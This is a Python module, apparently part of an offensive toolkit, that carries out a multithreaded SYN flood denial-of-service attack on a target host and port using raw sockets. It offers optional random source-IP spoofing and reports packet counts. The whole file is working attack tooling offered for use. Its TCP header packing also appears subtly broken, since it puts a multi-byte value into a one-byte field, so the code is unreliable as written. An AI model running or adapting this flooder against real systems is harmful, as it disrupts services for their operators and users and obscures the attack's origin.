import random, socket, struct, threading, time
from core import cleanup
from core.colors import Colors

class DOSSyn:
    def __init__(self, engine, target, threads=50, port=80, spoof=False, spoof_prefix=None):
        self.e, self.target, self.threads, self.dst_port, self.spoof = engine, target, int(threads), int(port), bool(spoof)
        try: self.dst_ip = socket.gethostbyname(target)
        except Exception: self.dst_ip = target
        self.stop_event = threading.Event(); self.sent = 0; self.err = 0; self.lock = threading.Lock()
    def run(self):
        if not cleanup.is_root(): Colors.warn("dos_syn: root required"); return
        try:
            t = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW); t.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1); t.close()
        except Exception: Colors.err("dos_syn: raw sockets not available on this OS"); return
        Colors.info(f"SYN flood {self.threads} workers → {self.dst_ip}:{self.dst_port} — Ctrl+C to stop")
        ws = [threading.Thread(target=self._w, daemon=True) for _ in range(self.threads)]
        [w.start() for w in ws]
        try:
            while any(w.is_alive() for w in ws): time.sleep(0.5)
        except KeyboardInterrupt:
            print(); Colors.info("stopping SYN flood")
        finally:
            self.stop_event.set(); [w.join(timeout=2) for w in ws]
        Colors.info(f"done — SYN sent {self.sent:,} err {self.err:,}")
        self.e.extra_blocks["dos_syn"] = {"target": self.dst_ip, "port": self.dst_port, "sent": self.sent, "err": self.err}
    def _w(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW); s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1); s.settimeout(1)
        except Exception: return
        try:
            while not self.stop_event.is_set():
                try:
                    src = ".".join(str(random.randint(1,254)) for _ in range(4)) if self.spoof else "127.0.0.1"
                    sb, db = socket.inet_aton(src), socket.inet_aton(self.dst_ip)
                    sp, seq = random.randint(1024,65535), random.randint(1,0xFFFFFFFF)
                    tcp = struct.pack("!HHLLBBHHH", sp, self.dst_port, seq, 0, (5<<12)|0x02, 64240, 0, 0, 0)
                    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, random.randint(1,65535), 0, 64, 6, 0, sb, db)
                    s.sendto(ip+tcp, (self.dst_ip, 0))
                    with self.lock: self.sent += 1
                except Exception:
                    with self.lock: self.err += 1; time.sleep(0.005)
        finally:
            try: s.close()
            except Exception: pass
